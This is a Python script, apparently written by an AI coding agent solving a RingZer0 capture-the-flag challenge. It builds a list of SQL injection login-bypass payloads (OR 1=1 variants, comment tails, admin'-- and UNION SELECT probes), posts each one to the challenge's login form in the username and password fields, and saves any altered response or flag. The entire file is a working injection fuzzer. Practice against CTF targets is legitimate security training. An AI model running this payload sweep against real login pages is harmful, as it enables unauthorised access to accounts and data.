#!/usr/bin/env python3
import difflib
import re
import sys
from pathlib import Path

import requests


BASE = "http://challenges.ringzer0ctf.com:10003/"
OUT = Path("/work/solve/attempt-codex-01")
NONCE = sys.argv[1] if len(sys.argv) > 1 else "codex-sweep"


def norm(text):
    text = re.sub(r"(?is)<style.*?</style>", " ", text)
    text = re.sub(r"(?is)<script.*?</script>", " ", text)
    text = re.sub(r"(?is)<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", text).strip()


def main():
    s = requests.Session()
    baseline = s.get(BASE, timeout=10)
    baseline_text = norm(baseline.text)
    (OUT / "baseline.html").write_text(baseline.text, encoding="utf-8")
    print(f"NONCE={NONCE}")
    print(f"BASE status={baseline.status_code} len={len(baseline.text)} text={baseline_text!r}")

    payloads = []
    starts = ["'", "\"", "')", "\")", "' OR ", "\" OR ", "' or ", "\" or "]
    true_exprs = ["1=1", "'1'='1'", "\"1\"=\"1\"", "2>1"]
    tails = ["--", "-- ", "-- -", "#", "/*", ") -- -", ")#"]
    for start in starts:
        for expr in true_exprs:
            for tail in tails:
                payloads.append(start + expr + " " + tail)
    payloads += [
        "admin",
        "administrator",
        "admin'--",
        "admin' -- -",
        "admin'#",
        "admin')-- -",
        "admin\")-- -",
        "admin' or '1'='1",
        "admin' or '1'='1'-- -",
        "admin' or 1=1 limit 1-- -",
        "admin' OR TRUE-- -",
        "' union select 1-- -",
        "' union select 1,2-- -",
        "' union select 1,2,3-- -",
        "' union select null-- -",
        "' union select null,null-- -",
        "' union select null,null,null-- -",
    ]

    flag_re = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*()+,./:;<=>?\\[\\]`|~'\"-]+")
    seen = set()
    for idx, p in enumerate(payloads):
        if p in seen:
            continue
        seen.add(p)
        r = s.post(BASE, data={"username": p, "password": "x"}, timeout=10, allow_redirects=True)
        text = norm(r.text)
        flags = flag_re.findall(r.text)
        changed = text != baseline_text
        if flags or changed or r.status_code != 200 or len(r.text) != len(baseline.text):
            print(f"IDX={idx} PAYLOAD={p!r} status={r.status_code} len={len(r.text)} changed={changed} flags={flags}")
            print(f"TEXT={text!r}")
            diff = list(difflib.unified_diff([baseline_text], [text], fromfile="base", tofile=f"idx{idx}", lineterm=""))
            if diff:
                print("DIFF=" + " | ".join(diff[:12]))
            (OUT / f"response_{idx}.html").write_text(r.text, encoding="utf-8")

        # Also try the payload in password with a plain admin username.
        r2 = s.post(BASE, data={"username": "admin", "password": p}, timeout=10, allow_redirects=True)
        text2 = norm(r2.text)
        flags2 = flag_re.findall(r2.text)
        changed2 = text2 != baseline_text
        if flags2 or changed2 or r2.status_code != 200 or len(r2.text) != len(baseline.text):
            print(f"IDX={idx} ADMIN_PASS_PAYLOAD={p!r} status={r2.status_code} len={len(r2.text)} changed={changed2} flags={flags2}")
            print(f"TEXT={text2!r}")
            (OUT / f"response_adminpass_{idx}.html").write_text(r2.text, encoding="utf-8")


if __name__ == "__main__":
    main()
